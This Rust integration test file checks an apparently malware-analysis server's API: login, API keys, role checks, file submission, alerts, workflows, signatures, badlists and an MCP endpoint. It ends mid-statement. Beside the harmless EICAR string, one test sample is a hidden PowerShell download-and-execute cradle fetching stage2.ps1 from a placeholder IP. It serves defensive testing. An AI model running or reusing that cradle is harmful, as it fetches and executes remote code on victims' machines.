use std::io::{Cursor, Read, Write};
use std::time::Duration;

use axum::body::{to_bytes, Body};
use axum::http::header::{AUTHORIZATION, CONTENT_DISPOSITION, CONTENT_TYPE, COOKIE, SET_COOKIE};
use axum::http::{Method, Request, StatusCode};
use axum::Router;
use base64::Engine as _;
use gantry_core::{EngineConfig, GantryEngine};
use gantry_markings::ClassificationEngine;
use gantry_server::{build_router, AppState};
use gantry_store::Storage;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use tempfile::tempdir;
use tower::ServiceExt;
use zip::write::SimpleFileOptions;
use zip::{ZipArchive, ZipWriter};

const EICAR_BYTES: &[u8] = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

struct TestHarness {
    app: Router,
    state: AppState,
    _dir: tempfile::TempDir,
}

impl TestHarness {
    fn new(no_auth: bool) -> Self {
        let dir = tempdir().expect("tempdir");
        let markings = ClassificationEngine::default();
        let storage = Storage::open(dir.path(), markings).expect("open storage");
        storage
            .db
            .seed_default_admin("test-admin-pw", storage.markings.restricted())
            .expect("seed admin");

        let engine = GantryEngine::new(
            storage,
            EngineConfig {
                alert_threshold: 500,
                ..EngineConfig::default()
            },
        );
        engine.bootstrap().expect("bootstrap engine");

        let state = AppState::new(engine, no_auth, None, 500);
        let app = build_router(state.clone());
        Self {
            app,
            state,
            _dir: dir,
        }
    }

    async fn send(&self, req: Request<Body>) -> (StatusCode, axum::http::HeaderMap, Vec<u8>) {
        let resp = self.app.clone().oneshot(req).await.expect("router oneshot");
        let status = resp.status();
        let headers = resp.headers().clone();
        let bytes = to_bytes(resp.into_body(), 16 * 1024 * 1024)
            .await
            .expect("read body")
            .to_vec();
        (status, headers, bytes)
    }

    async fn json_req(
        &self,
        method: Method,
        uri: &str,
        cookie: Option<&str>,
        body: Option<Value>,
    ) -> (StatusCode, axum::http::HeaderMap, Value) {
        let mut builder = Request::builder().method(method).uri(uri);
        if let Some(c) = cookie {
            builder = builder.header(COOKIE, c);
        }
        let req = if let Some(b) = body {
            builder
                .header(CONTENT_TYPE, "application/json")
                .body(Body::from(b.to_string()))
                .unwrap()
        } else {
            builder.body(Body::empty()).unwrap()
        };

        let (status, headers, bytes) = self.send(req).await;
        let json: Value = serde_json::from_slice(&bytes).unwrap_or_else(|e| {
            panic!(
                "expected JSON response from {uri} (status {status}), got error {e}: {}",
                String::from_utf8_lossy(&bytes)
            )
        });
        (status, headers, json)
    }

    async fn login_admin(&self) -> String {
        let (status, headers, body) = self
            .json_req(
                Method::POST,
                "/api/v4/auth/login/",
                None,
                Some(json!({ "user": "admin", "password": "test-admin-pw" })),
            )
            .await;
        assert_eq!(status, StatusCode::OK, "login failed: {body}");
        assert_eq!(body["api_status_code"], 200);
        assert_eq!(body["api_response"]["username"], "admin");

        let set_cookie = headers
            .get(SET_COOKIE)
            .expect("Set-Cookie header on login")
            .to_str()
            .unwrap();
        let pair = set_cookie
            .split(';')
            .next()
            .expect("cookie key=val")
            .to_string();
        assert!(pair.starts_with("gantry_session="));
        pair
    }
}

fn build_multipart_body(
    boundary: &str,
    files: &[(&str, &str, &[u8])],
    params_json: Option<&str>,
) -> Vec<u8> {
    let mut out = Vec::new();
    for (field, filename, data) in files {
        write!(
            &mut out,
            "--{boundary}\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{filename}\"\r\nContent-Type: application/octet-stream\r\n\r\n"
        )
        .unwrap();
        out.extend_from_slice(data);
        out.extend_from_slice(b"\r\n");
    }
    if let Some(json_str) = params_json {
        write!(
            &mut out,
            "--{boundary}\r\nContent-Disposition: form-data; name=\"json\"\r\nContent-Type: application/json\r\n\r\n{json_str}\r\n"
        )
        .unwrap();
    }
    write!(&mut out, "--{boundary}--\r\n").unwrap();
    out
}

fn make_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut zw = ZipWriter::new(&mut buf);
        let opts = SimpleFileOptions::default();
        for (name, content) in entries {
            zw.start_file(*name, opts).unwrap();
            zw.write_all(content).unwrap();
        }
        zw.finish().unwrap();
    }
    buf.into_inner()
}

#[tokio::test]
async fn auth_login_cookie_apikey_rbac_and_no_auth_flow() {
    let h = TestHarness::new(false);

    // 1. Unauthenticated request returns 401 with ApiEnvelope
    let (status, _, body) = h
        .json_req(Method::GET, "/api/v4/user/whoami/", None, None)
        .await;
    assert_eq!(status, StatusCode::UNAUTHORIZED);
    assert_eq!(body["api_status_code"], 401);
    assert!(!body["api_error_message"].as_str().unwrap().is_empty());

    // 2. Unauthenticated /healthz still succeeds
    let (status, _, health) = h.json_req(Method::GET, "/healthz", None, None).await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(health["status"], "ok");

    // 3. Login with cookie + whoami (both with and without trailing slash)
    let cookie = h.login_admin().await;
    let (status, _, me) = h
        .json_req(Method::GET, "/api/v4/user/whoami", Some(&cookie), None)
        .await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(me["api_response"]["username"], "admin");
    assert_eq!(me["api_response"]["is_admin"], true);
    assert!(me["api_response"]["classification_definition"]["levels_map"].is_object());

    // 4. Create API key and authenticate via BOTH X-User/X-Apikey and Authorization: Bearer
    let (status, _, key_resp) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/apikey/",
            Some(&cookie),
            Some(json!({ "name": "ci-key", "acl": ["R", "W", "E"] })),
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    let apikey = key_resp["api_response"]["apikey"]
        .as_str()
        .expect("raw apikey")
        .to_string();
    assert!(apikey.starts_with("gnt_"));

    let req_headers = Request::builder()
        .method(Method::GET)
        .uri("/api/v4/user/whoami/")
        .header("x-user", "admin")
        .header("x-apikey", &apikey)
        .body(Body::empty())
        .unwrap();
    let (st, _, bytes) = h.send(req_headers).await;
    assert_eq!(st, StatusCode::OK);
    let v: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(v["api_response"]["username"], "admin");

    let req_bearer = Request::builder()
        .method(Method::GET)
        .uri("/api/v4/user/whoami")
        .header(AUTHORIZATION, format!("Bearer {apikey}"))
        .body(Body::empty())
        .unwrap();
    let (st, _, bytes) = h.send(req_bearer).await;
    assert_eq!(st, StatusCode::OK);
    let v: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(v["api_response"]["username"], "admin");

    // 5. Create a non-admin TLP:CLEAR analyst user and verify RBAC (403 on admin endpoints)
    let (status, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/user/analyst1/",
            Some(&cookie),
            Some(json!({
                "name": "Analyst One",
                "email": "analyst1@gantry.local",
                "password": "analyst-password",
                "classification": "TLP:CLEAR",
                "is_admin": false,
            })),
        )
        .await;
    assert_eq!(status, StatusCode::OK);

    let (status, headers, _) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/login/",
            None,
            Some(json!({ "user": "analyst1", "password": "analyst-password" })),
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    let analyst_cookie = headers
        .get(SET_COOKIE)
        .unwrap()
        .to_str()
        .unwrap()
        .split(';')
        .next()
        .unwrap()
        .to_string();

    let (status, _, _) = h
        .json_req(
            Method::GET,
            "/api/v4/user/list/",
            Some(&analyst_cookie),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::FORBIDDEN);

    // 6. Revoke API key and verify Bearer auth is now rejected
    let (status, _, _) = h
        .json_req(
            Method::DELETE,
            "/api/v4/auth/apikey/ci-key/",
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK);

    let req_revoked = Request::builder()
        .method(Method::GET)
        .uri("/api/v4/user/whoami/")
        .header(AUTHORIZATION, format!("Bearer {apikey}"))
        .body(Body::empty())
        .unwrap();
    let (st, _, _) = h.send(req_revoked).await;
    assert_eq!(st, StatusCode::UNAUTHORIZED);

    // 7. Logout invalidates session cookie
    let (status, _, _) = h
        .json_req(Method::GET, "/api/v4/auth/logout/", Some(&cookie), None)
        .await;
    assert_eq!(status, StatusCode::OK);
    let (status, _, _) = h
        .json_req(Method::GET, "/api/v4/user/whoami/", Some(&cookie), None)
        .await;
    assert_eq!(status, StatusCode::UNAUTHORIZED);

    // 8. --no-auth mode auto-authenticates as admin
    let h_noauth = TestHarness::new(true);
    let (status, _, me) = h_noauth
        .json_req(Method::GET, "/api/v4/user/whoami/", None, None)
        .await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(me["api_response"]["username"], "admin");
    assert_eq!(me["api_response"]["no_auth"], true);
}

#[tokio::test]
async fn multipart_eicar_and_zip_powershell_submission_file_endpoints_and_alerts_workflow() {
    let h = TestHarness::new(false);
    let cookie = h.login_admin().await;

    // 1. Submit EICAR via multipart/form-data to /api/v4/submit/
    let boundary = "----GantryTestBoundaryEicar";
    let mp_body = build_multipart_body(
        boundary,
        &[("bin", "eicar.com", EICAR_BYTES)],
        Some(r#"{"description":"EICAR e2e test","generate_alert":true}"#),
    );
    let req = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/submit/")
        .header(COOKIE, &cookie)
        .header(
            CONTENT_TYPE,
            format!("multipart/form-data; boundary={boundary}"),
        )
        .body(Body::from(mp_body))
        .unwrap();
    let (status, _, bytes) = h.send(req).await;
    assert_eq!(status, StatusCode::OK);
    let sub_env: Value = serde_json::from_slice(&bytes).unwrap();
    let eicar_sid = sub_env["api_response"]["sid"]
        .as_str()
        .expect("eicar sid")
        .to_string();
    let eicar_sha = sub_env["api_response"]["files"][0]["sha256"]
        .as_str()
        .expect("eicar sha256")
        .to_string();

    // Wait for pipeline completion
    let finished = h
        .state
        .engine
        .wait_for_submission(&eicar_sid, Duration::from_secs(30))
        .await
        .expect("wait eicar");
    assert_eq!(finished.state, gantry_models::SubmissionState::Completed);
    assert!(
        finished.max_score >= 1000,
        "expected score >= 1000, got {}",
        finished.max_score
    );

    // 2. Verify /submission/full/{sid}/, /submission/tree/{sid}/, /submission/summary/{sid}/
    let (status, _, full_resp) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/submission/full/{eicar_sid}/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    assert!(
        full_resp["api_response"]["submission"]["max_score"]
            .as_i64()
            .unwrap()
            >= 1000
    );
    assert_eq!(
        full_resp["api_response"]["submission"]["verdict"],
        "highly_malicious"
    );
    assert!(!full_resp["api_response"]["results"]
        .as_object()
        .unwrap()
        .is_empty());
    assert!(!full_resp["api_response"]["file_tree"]
        .as_array()
        .unwrap()
        .is_empty());

    let (status, _, tree_resp) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/submission/tree/{eicar_sid}/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(
        tree_resp["api_response"]["tree"].as_array().unwrap().len(),
        1
    );

    let (status, _, summary_resp) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/submission/summary/{eicar_sid}/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    assert!(summary_resp["api_response"]["heuristics"].is_object());

    // 3. Verify file info, file result, hash_search, ontology on EICAR
    let (status, _, fi) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/file/info/{eicar_sha}/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(fi["api_response"]["size"], 68);

    let (status, _, fr) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/file/result/{eicar_sha}/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    assert!(!fr["api_response"]["results"].as_array().unwrap().is_empty());

    // Hash search
    let (status, _, hs) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/hash_search/{eicar_sha}/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(hs["api_response"]["files"].as_array().unwrap().len(), 1);
    assert!(!hs["api_response"]["submissions"]
        .as_array()
        .unwrap()
        .is_empty());

    // Ontology
    let (status, _, ont) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/ontology/submission/{eicar_sid}/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    assert!(!ont["api_response"].as_array().unwrap().is_empty());

    // 4. Submit ZIP containing a suspicious PowerShell script via multipart
    let ps_payload = b"powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command \"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://198.51.100.77/stage2.ps1')\"\n";
    let zip_payload = make_zip(&[("dropper.ps1", ps_payload)]);
    let mp_zip = build_multipart_body(
        "----GantryZipBoundary",
        &[("bin", "bundle.zip", &zip_payload)],
        Some(r#"{"description":"ZIP PowerShell test"}"#),
    );
    let req_zip = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/submit")
        .header(COOKIE, &cookie)
        .header(
            CONTENT_TYPE,
            "multipart/form-data; boundary=----GantryZipBoundary",
        )
        .body(Body::from(mp_zip))
        .unwrap();
    let (st, _, bytes) = h.send(req_zip).await;
    assert_eq!(st, StatusCode::OK);
    let zip_sub: Value = serde_json::from_slice(&bytes).unwrap();
    let zip_sid = zip_sub["api_response"]["sid"].as_str().unwrap().to_string();

    let zip_done = h
        .state
        .engine
        .wait_for_submission(&zip_sid, Duration::from_secs(30))
        .await
        .expect("wait zip");
    assert_eq!(zip_done.state, gantry_models::SubmissionState::Completed);
    assert!(
        zip_done.file_count >= 2,
        "expected extracted child file in ZIP submission"
    );

    let (st, _, zip_full) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/submission/full/{zip_sid}/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let root_children = zip_full["api_response"]["file_tree"][0]["children"]
        .as_array()
        .expect("root children");
    assert!(
        !root_children.is_empty(),
        "expected dropper.ps1 child in file_tree"
    );
    let ps_sha = root_children[0]["sha256"]
        .as_str()
        .expect("child sha256")
        .to_string();

    // Verify hex dump, strings, raw download, and ZIP download on extracted PowerShell script
    let (status, _, hex_resp) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/file/hex/{ps_sha}/?offset=0&length=64"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK, "hex endpoint failed: {hex_resp}");
    assert_eq!(
        hex_resp["api_response"]["total_size"],
        ps_payload.len() as u64
    );
    assert_eq!(
        hex_resp["api_response"]["hex_lines"]
            .as_array()
            .unwrap()
            .len(),
        4
    );

    let (status, _, strings_resp) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/file/strings/{ps_sha}/?min_len=4&limit=50"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    let strings_arr = strings_resp["api_response"]["strings"].as_array().unwrap();
    assert!(strings_arr
        .iter()
        .any(|s| s["value"].as_str().unwrap().contains("powershell.exe")));

    // Raw download
    let raw_req = Request::builder()
        .method(Method::GET)
        .uri(format!(
            "/api/v4/file/download/{ps_sha}/?encoding=raw&name=dropper.ps1"
        ))
        .header(COOKIE, &cookie)
        .body(Body::empty())
        .unwrap();
    let (st, _, raw_bytes) = h.send(raw_req).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(raw_bytes, ps_payload);

    // ZIP download
    let zip_dl_req = Request::builder()
        .method(Method::GET)
        .uri(format!(
            "/api/v4/file/download/{ps_sha}/?encoding=zip&name=dropper.ps1"
        ))
        .header(COOKIE, &cookie)
        .body(Body::empty())
        .unwrap();
    let (st, headers, zip_dl_bytes) = h.send(zip_dl_req).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(
        headers.get(CONTENT_TYPE).unwrap().to_str().unwrap(),
        "application/zip"
    );
    let mut archive = ZipArchive::new(Cursor::new(zip_dl_bytes)).expect("valid zip download");
    assert_eq!(archive.len(), 1);
    let mut extracted = Vec::new();
    archive
        .by_index(0)
        .unwrap()
        .read_to_end(&mut extracted)
        .unwrap();
    assert_eq!(extracted, ps_payload);

    // Resubmit & delete submission
    let (st, _, resub) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/submission/{zip_sid}/resubmit/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let resub_sid = resub["api_response"]["sid"].as_str().unwrap().to_string();
    let _ = h
        .state
        .engine
        .wait_for_submission(&resub_sid, Duration::from_secs(30))
        .await
        .expect("wait resubmit");
    let (st, _, del_resp) = h
        .json_req(
            Method::DELETE,
            &format!("/api/v4/submission/{resub_sid}/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(del_resp["api_response"]["success"], true);

    // 5. Alerts: EICAR generated an alert automatically; exercise verdict, label, status, priority, ownership, workflow retroactive run
    let (st, _, alerts_list) = h
        .json_req(Method::GET, "/api/v4/alert/?rows=20", Some(&cookie), None)
        .await;
    assert_eq!(st, StatusCode::OK);
    let alert_items = alerts_list["api_response"]["items"].as_array().unwrap();
    assert!(
        !alert_items.is_empty(),
        "expected at least one alert from EICAR"
    );
    let alert_id = alert_items[0]["alert_id"].as_str().unwrap().to_string();

    // Verdict vote
    let (st, _, _) = h
        .json_req(
            Method::PUT,
            &format!("/api/v4/alert/verdict/{alert_id}/malicious/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    // Add & remove labels
    let (st, _, _) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/alert/label/{alert_id}/"),
            Some(&cookie),
            Some(json!({ "labels": ["EICAR", "TEMP_LABEL"] })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let (st, _, _) = h
        .json_req(
            Method::DELETE,
            &format!("/api/v4/alert/label/{alert_id}/TEMP_LABEL/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    // Priority, status, ownership
    let (st, _, _) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/alert/priority/{alert_id}/"),
            Some(&cookie),
            Some(json!({ "priority": "CRITICAL" })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    let (st, _, _) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/alert/status/{alert_id}/"),
            Some(&cookie),
            Some(json!({ "status": "TRIAGED" })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    let (st, _, own) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/alert/ownership/{alert_id}/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(own["api_response"]["owner"], "admin");

    let (st, _, updated_alert) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/alert/{alert_id}/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(updated_alert["api_response"]["status"], "TRIAGED");
    assert_eq!(updated_alert["api_response"]["priority"], "CRITICAL");
    assert_eq!(updated_alert["api_response"]["owner"], "admin");
    assert_eq!(
        updated_alert["api_response"]["verdict_malicious"],
        json!(["admin"])
    );
    assert_eq!(updated_alert["api_response"]["labels"], json!(["EICAR"]));

    // Alert statistics
    let (st, _, stats) = h
        .json_req(
            Method::GET,
            "/api/v4/alert/statistics/",
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert!(stats["api_response"]["total"].as_u64().unwrap() >= 1);

    // Workflow create + retroactive run
    let (st, _, wf_created) = h
        .json_req(
            Method::POST,
            "/api/v4/workflow/",
            Some(&cookie),
            Some(json!({
                "name": "Escalate EICAR Alerts",
                "query": "score:>=500",
                "labels": ["AUTO_ESCALATED"],
                "priority": "CRITICAL",
                "status": "MALICIOUS",
                "enabled": true,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let wf_id = wf_created["api_response"]["workflow_id"]
        .as_str()
        .unwrap()
        .to_string();

    let (st, _, wf_run) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/workflow/{wf_id}/run/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert!(wf_run["api_response"]["matched"].as_u64().unwrap() >= 1);
    assert!(wf_run["api_response"]["updated"].as_u64().unwrap() >= 1);

    // Verify alert picked up AUTO_ESCALATED label and MALICIOUS status
    let (st, _, post_wf) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/alert/{alert_id}/"),
            Some(&cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(post_wf["api_response"]["status"], "MALICIOUS");
    assert!(post_wf["api_response"]["labels"]
        .as_array()
        .unwrap()
        .iter()
        .any(|l| l == "AUTO_ESCALATED"));
}

#[tokio::test]
async fn search_services_signatures_lists_mcp_worker_and_embedded_spa() {
    let h = TestHarness::new(true);

    // 1. Search fields & global search
    let (st, _, fields) = h
        .json_req(Method::GET, "/api/v4/search/fields/", None, None)
        .await;
    assert_eq!(st, StatusCode::OK);
    assert!(fields["api_response"]["submission"].is_array());
    assert!(fields["api_response"]["alert"].is_array());

    let (st, _, all_search) = h
        .json_req(
            Method::GET,
            "/api/v4/search/all/?query=*&rows=50",
            None,
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert!(all_search["api_response"]["total"].as_u64().unwrap() > 0);
    assert!(all_search["api_response"]["facets"]["index"].is_object());

    // 2. Services list, constants, toggle enabled
    let (st, _, svcs) = h
        .json_req(Method::GET, "/api/v4/service/all/", None, None)
        .await;
    assert_eq!(st, StatusCode::OK);
    let svc_list = svcs["api_response"].as_array().unwrap();
    assert_eq!(svc_list.len(), 12);

    let (st, _, constants) = h
        .json_req(Method::GET, "/api/v4/service/constants/", None, None)
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(
        constants["api_response"]["stages"]
            .as_array()
            .unwrap()
            .len(),
        5
    );

    let (st, _, _) = h
        .json_req(
            Method::PUT,
            "/api/v4/service/Characterize/",
            None,
            Some(json!({ "enabled": false, "timeout": 90 })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let (st, _, svc_after) = h
        .json_req(Method::GET, "/api/v4/service/Characterize/", None, None)
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(svc_after["api_response"]["enabled"], false);
    assert_eq!(svc_after["api_response"]["timeout"], 90);

    // 3. Heuristics
    let (st, _, heurs) = h
        .json_req(Method::GET, "/api/v4/heuristic/", None, None)
        .await;
    assert_eq!(st, StatusCode::OK);
    assert!(heurs["api_response"]["total"].as_u64().unwrap() >= 10);

    // 4. Signatures CRUD + status change (including simultaneous `type` & `sig_type` from React UI)
    let (st, _, sig_created) = h
        .json_req(
            Method::POST,
            "/api/v4/signature/",
            None,
            Some(json!({
                "name": "Custom_E2E_Rule",
                "source": "custom",
                "sig_type": "yara",
                "type": "yara",
                "status": "DEPLOYED",
                "description": "Integration test rule",
                "data": "rule Custom_E2E_Rule { strings: $a = \"GANTRY_MAGIC\" condition: $a }",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let sig_id = sig_created["api_response"]["id"]
        .as_str()
        .unwrap()
        .to_string();

    let (st, _, _) = h
        .json_req(
            Method::PUT,
            &format!("/api/v4/signature/change_status/{sig_id}/NOISY/"),
            None,
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    let (st, _, sig_get) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/signature/{sig_id}/"),
            None,
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(sig_get["api_response"]["status"], "NOISY");

    let (st, _, _) = h
        .json_req(
            Method::DELETE,
            &format!("/api/v4/signature/{sig_id}/"),
            None,
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    // 5. Badlist & Safelist CRUD + enable toggle (with BOTH `type` and `entry_type` as React sends)
    let fake_sha = "a".repeat(64);
    let (st, _, bad_add) = h
        .json_req(
            Method::POST,
            "/api/v4/badlist/",
            None,
            Some(json!({
                "entry_type": "file",
                "type": "file",
                "hashes": { "sha256": fake_sha },
                "enabled": true,
                "sources": [{ "name": "analyst", "type": "user", "reason": ["Known bad"] }],
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let bad_id = bad_add["api_response"]["hash"]
        .as_str()
        .unwrap()
        .to_string();
    assert_eq!(bad_id, fake_sha);

    let (st, _, _) = h
        .json_req(
            Method::PUT,
            &format!("/api/v4/badlist/enable/{bad_id}/"),
            None,
            Some(json!({ "enabled": false })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let (st, _, bad_get) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/badlist/{bad_id}/"),
            None,
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(bad_get["api_response"]["enabled"], false);
    let (st, _, _) = h
        .json_req(
            Method::DELETE,
            &format!("/api/v4/badlist/{bad_id}/"),
            None,
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    let (st, _, safe_add) = h
        .json_req(
            Method::POST,
            "/api/v4/safelist/",
            None,
            Some(json!({
                "entry_type": "tag",
                "type": "tag",
                "tag": { "type": "network.static.domain", "value": "trusted.example" },
                "enabled": true,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let safe_id = safe_add["api_response"]["id"].as_str().unwrap().to_string();
    let (st, _, _) = h
        .json_req(
            Method::DELETE,
            &format!("/api/v4/safelist/{safe_id}/"),
            None,
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    // 6. System status, classification, configuration
    let (st, _, sys) = h
        .json_req(Method::GET, "/api/v4/system/status/", None, None)
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(sys["api_response"]["status"], "online");
    assert_eq!(
        sys["api_response"]["services_summary"]
            .as_array()
            .unwrap()
            .len(),
        12
    );

    let (st, _, cls) = h
        .json_req(Method::GET, "/api/v4/system/classification/", None, None)
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(cls["api_response"]["unrestricted"], "TLP:CLEAR");

    let (st, _, cfg) = h
        .json_req(Method::GET, "/api/v4/help/configuration/", None, None)
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(cfg["api_response"]["alert_threshold"], 500);

    // 7. External Worker API
    let (st, _, reg) = h
        .json_req(
            Method::PUT,
            "/api/v1/service/register/",
            None,
            Some(json!({
                "name": "ExternalSandbox",
                "version": "1.0.0",
                "description": "External test worker",
                "category": "Dynamic Analysis",
                "stage": "SECONDARY",
                "enabled": true,
                "accepts": "executable/.*",
                "timeout": 60,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(reg["api_response"]["is_external"], true);

    let blob = b"worker-extracted-artifact";
    let blob_sha = hex::encode(Sha256::digest(blob));
    let put_req = Request::builder()
        .method(Method::PUT)
        .uri(format!("/api/v1/service/file/{blob_sha}/"))
        .body(Body::from(&blob[..]))
        .unwrap();
    let (st, _, _) = h.send(put_req).await;
    assert_eq!(st, StatusCode::OK);

    let get_req = Request::builder()
        .method(Method::GET)
        .uri(format!("/api/v1/service/file/{blob_sha}/"))
        .body(Body::empty())
        .unwrap();
    let (st, _, fetched) = h.send(get_req).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(fetched, blob);

    // 8. Built-in MCP JSON-RPC 2.0 endpoint
    let (st, _, mcp_init) = h
        .json_req(
            Method::POST,
            "/api/v4/mcp",
            None,
            Some(json!({
                "jsonrpc": "2.0",
                "id": 1,
                "method": "initialize",
                "params": {}
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(mcp_init["jsonrpc"], "2.0");
    assert_eq!(mcp_init["result"]["serverInfo"]["name"], "gantry");

    let (st, _, mcp_tools) = h
        .json_req(
            Method::POST,
            "/api/v4/mcp",
            None,
            Some(json!({
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/list",
                "params": {}
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let tools = mcp_tools["result"]["tools"].as_array().unwrap();
    assert_eq!(tools.len(), 14);

    let (st, _, mcp_submit) = h
        .json_req(
            Method::POST,
            "/api/v4/mcp",
            None,
            Some(json!({
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {
                    "name": "submit_content",
                    "arguments": {
                        "content": String::from_utf8_lossy(EICAR_BYTES),
                        "name": "mcp_eicar.com",
                        "wait": true
                    }
                }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(mcp_submit["result"]["isError"], false);
    let mcp_sub_text = mcp_submit["result"]["content"][0]["text"].as_str().unwrap();
    let mcp_sub_json: Value = serde_json::from_str(mcp_sub_text).unwrap();
    assert_eq!(mcp_sub_json["state"], "completed");
    assert!(mcp_sub_json["max_score"].as_i64().unwrap() >= 1000);

    let (st, _, mcp_svcs) = h
        .json_req(
            Method::POST,
            "/api/v4/mcp",
            None,
            Some(json!({
                "jsonrpc": "2.0",
                "id": 4,
                "method": "tools/call",
                "params": { "name": "list_services", "arguments": {} }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(mcp_svcs["result"]["isError"], false);

    // 9. Embedded React SPA serving + SPA deep-link fallback + JSON 404 for unknown /api/*
    let req_root = Request::builder().uri("/").body(Body::empty()).unwrap();
    let (st, headers, root_body) = h.send(req_root).await;
    assert_eq!(st, StatusCode::OK);
    assert!(headers
        .get(CONTENT_TYPE)
        .unwrap()
        .to_str()
        .unwrap()
        .contains("text/html"));
    let root_html = String::from_utf8_lossy(&root_body);
    assert!(root_html.contains("<!doctype html>") || root_html.contains("<html"));

    let req_spa = Request::builder()
        .uri("/alerts")
        .body(Body::empty())
        .unwrap();
    let (st, _, spa_body) = h.send(req_spa).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(spa_body, root_body);

    let req_deep = Request::builder()
